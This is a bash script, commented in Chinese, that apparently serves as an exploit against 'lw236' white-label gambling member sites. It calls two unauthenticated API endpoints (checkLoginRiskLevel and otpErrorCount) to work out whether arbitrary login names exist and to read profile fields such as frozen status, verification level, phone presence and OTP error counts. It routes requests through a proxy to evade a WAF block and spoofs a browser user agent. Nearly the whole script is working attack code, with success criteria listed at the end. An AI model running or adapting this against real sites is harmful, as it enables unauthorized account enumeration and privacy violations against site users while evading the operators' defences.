#!/usr/bin/env bash
# lw236 系白标博彩会员站 未授权账号画像泄露验证
# 用法: bash lw236_risk_profile_leak.sh https://<TARGET> [http://user:pass@proxy:port]
# 前置: 出口被 WAF 封禁时需经 HTTP 代理（$2 或环境变量 PROXY）
set -u
BASE="${1:?usage: $0 https://<target> [proxy]}"
PROXY="${2:-${PROXY:-}}"
PX=""
[ -n "$PROXY" ] && PX="-x $PROXY"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

risk() {
  # 画像接口: 只服务端取 loginName；其余字段随意填，无需真实口令
  local n="$1"
  curl -sk $PX -X POST "$BASE/api/user/checkLoginRiskLevel" \
    -H 'Content-Type: application/json' -A "$UA" -H "Referer: $BASE/" \
    --data-binary "{\"loginName\":\"$n\",\"loginType\":\"1\",\"areaCode\":\"86\",\"phone\":\"13800138000\",\"password\":\"Aa123456789\"}"
}

otp() {
  # OTP 错误计数: 字段是 loginName，不是 account
  local n="$1"
  curl -sk $PX -X POST "$BASE/api/user/otpErrorCount" \
    -H 'Content-Type: application/json' -A "$UA" \
    --data-binary "{\"loginName\":\"$n\"}"
}

# 0) 阴性对照：随机不存在账号，确认 oracle 可用
probe="qqzz$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
echo "[*] negative control (risk): $probe"
echo "    $(risk "$probe")"
echo "[*] negative control (otp):  $probe"
echo "    $(otp  "$probe")"

# 1) 画像查询
for n in "${@:3}"; do
  echo "[*] risk  $n => $(risk "$n")"
  echo "[*] otp   $n => $(otp  "$n")"
  sleep 0.8
done

# 判据:
#   存在账号 -> data 含 legacyFrozen / verifyLevel:"L2" / hasPhone 等注册态字段
#   不存在   -> data 仅 verifyLevel:"L0"/"L1" (+sliderMode:"2")
#   otp 存在 -> {"code":"10000","data":{"count":N}}
#   otp 不存在或字段错 -> {"code":"30000","message":"请输入账号"}
#   攻击前后均须走可用代理，直连会被 WAF 拦（返回挑战页/非 JSON）